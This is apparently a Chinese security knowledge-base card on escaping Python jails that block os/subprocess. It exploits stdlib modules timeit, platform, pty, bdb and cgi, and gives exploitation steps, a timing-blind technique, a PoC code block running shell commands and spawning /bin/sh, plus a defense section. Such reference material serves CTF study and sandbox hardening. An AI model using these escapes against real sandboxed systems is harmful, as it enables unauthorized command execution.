---
id: binary-pwn-sandbox-escape-pyjail-obscure-stdlib-command-entrypoints
title: pyjail 封禁 os/subprocess 后利用冷门标准库模块执行命令（timeit/platform/pty/bdb/cgi）
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-obscure-stdlib-command-entrypoints
tags:
- python
- pyjail
- sandbox-escape
- stdlib
- timeit
- platform
- pty
- bdb
- cgi
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V944
  verified_at: '2026-11-18T02:50:36+08:00'
  notes: 已对照原文 content.md 与唯一图片(01 作用域图)核对：timeit.sys/timeit.timeit、platform.os/sys/popen、pty.spawn/pty.os、bdb.os、cgi.os 入口与原文清单一致，原文 'bdb：bdb.os、cgi.sys' 的疑似笔误按真实模块行为(bdb 同时有 os/sys)表述。dedup 候选均非同链(subclass-traversal/deleted-builtins/NFKC/audit-hook 等机制不同)。本机核对：Python 3.12 platform.popen 已无、platform.os/sys 存在、timeit.sys 存在、bdb.os/sys、cgi.os/sys 存在；3.6/3.7 源码 platform.popen 为 os.popen 包装，与卡一致。未在目标 jail 环境复跑 PoC；技术类无受影响版本区间，未设 versions。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-pyjail-obscure-stdlib-command-entrypoints/
draft: false
kb_aliases:
- 冷门标准库模块执行命令
- timeit.timeit 表达式执行
- platform.popen 逃逸
- pty.spawn 逃逸
- bdb.os 别名
- cgi.os 别名
---

## 一句话结论

当 Python jail 只封了 `os`、`subprocess`、`__import__` 等常见危险名、却仍允许 import 其它标准库时，`timeit`、`platform`、`pty`、`bdb`、`cgi` 这些“冷门”模块本身就是命令执行入口：它们在模块级导入了 os/sys 并以属性暴露（`timeit.sys`、`platform.os`、`platform.sys`、`pty.os`、`bdb.os`、`cgi.os` 等），或直接提供 `platform.popen`、`pty.spawn`、`timeit.timeit` 这类 popen/spawn/表达式求值能力。

## 原理

- Python 模块导入时会执行模块体，其中的 `import os`、`import sys` 会在模块全局命名空间留下同名变量；因此 `platform.os`、`bdb.os`、`cgi.os`、`timeit.sys` 等属性就是真实的 os/sys 模块对象，可继续调用 `system`/`popen`/`modules`。
- `timeit.timeit(stmt, number=n)` 内部用 `compile`/`exec` 反复执行 `stmt` 字符串，等价于一个 eval 入口；即使返回值不回显，也可用带 `sleep` 的语句配合 `number=1` 与耗时差做时间盲注。`timeit.sys` 则提供 sys 模块，`sys.modules['os']` 在 os 已加载时直接可用。
- `platform.popen` 是对 `os.popen` 的包装，返回可按 `mode='r'` 读取的管道（旧版本 Python 存在；本机 Python 3.12 已无此属性）。`platform.os`/`platform.sys` 在 3.12 仍存在（本机核对）。
- `pty.spawn(argv)` 在 Unix 上基于 fork/execvp 直接拉起进程并接管终端，本身就是任意命令执行；`pty.os` 同时给出 os 模块。
- `bdb` 在模块级 `import os`、`import sys`（3.12 本机核对为 True）；`cgi` 同样暴露 os/sys，但自 3.13 起已从标准库移除。
- 为什么成立：黑名单匹配的是“危险名字/字符串”（如 `os.system`、`__import__`），而标准库模块是受信任代码，导入时已把危险引用带进进程；只要还能 import 任意模块，名字层的封锁就存在旁路。

## 触发条件

- 目标以 `eval`/`exec` 加源码黑名单、或删减 `__builtins__` 的方式做“沙箱”，但仍允许 import 标准库（或目标进程已加载这些模块且可经 `sys.modules` 等对象图访问）。
- 没有进程级隔离：os 模块仍能 fork/exec，或至少能打开 shell/管道。

## 利用步骤

1. 探测可用模块：能 import 的标准库往往远多于黑名单覆盖范围。
2. 按可用面选入口：
   - 直接 os 别名：`platform.os.system('id')`、`bdb.os.system('id')`、`cgi.os.system('id')`；
   - 管道/终端：`platform.popen('id', 'r').read()`、`pty.spawn('/bin/sh')`；
   - 表达式求值：`timeit.timeit("__import__('os').system('id')", number=1)`。
3. 无回显时用 `timeit` 的时间盲注：`timeit.timeit("__import__('time').sleep(2) if <条件> else 0", number=1)`，按耗时判定条件真假。

## PoC

```python
import timeit
timeit.sys.modules['os'].popen('id').read()
timeit.timeit("__import__('os').system('id')", number=1)   # timeit 会执行语句字符串

import platform
platform.os.system('id')                 # 3.12 仍存在
platform.popen('id', 'r').read()         # 旧版本 Python 存在；3.12 已无此属性

import pty                                # 仅 Unix
pty.spawn('/bin/sh')
pty.os.system('id')

import bdb
bdb.os.system('id')

import cgi
cgi.os.system('id')                       # cgi 在 3.13 起已移除
```

原文另列的 `commands` 仅 Python 2 可用；`f'{__import__("os").system("whoami")}'` 属于 f-string 表达式执行，不算模块入口。

## 变体与关联

- 若 import 也被完全封死，退回对象图：子类遍历取 `__init__.__globals__` 中的 os/builtins，或利用执行命名空间未隔离的模块对象 `__builtins__`（见 `binary-pwn-sandbox-escape-python-jail-subclass-traversal`、`binary-pwn-sandbox-escape-python-deleted-builtins-module-recovery`）。
- `timeit` 时间盲注也适用于结果不回显的 jail；语句内可先取 `timeit.sys.modules` 再调用任意模块。
- f-string 直接求值表达式见 `binary-pwn-sandbox-escape-python-ast-joinedstr-ctypes-open`。
- 若目标用审计钩子监控 `os.system`/`subprocess.Popen`，这些模块别名仍触发同一审计事件，需要审计钩子绕过卡中的手段（或换 ctypes 直调 libc）。

## 检测与防御

- 不要只做名字黑名单：对可 import 模块做白名单（`sys.meta_path` 限制/自定义 importer），或直接禁止不可信代码执行任意 import。
- 审计钩子应覆盖 `import`、`os.system`、`os.exec*`、`subprocess.Popen`、`pty.spawn` 等事件；但审计钩子不是隔离边界。
- 根本方案是进程/容器级隔离：seccomp 过滤 execve/fork、只读文件系统、低权限用户，不把 flag 放在可读路径。
- 检测信号：输入中出现 `timeit`、`platform`、`pty`、`bdb`、`cgi`、`popen`、`spawn` 等冷门模块名，或对这些模块属性的链式访问。
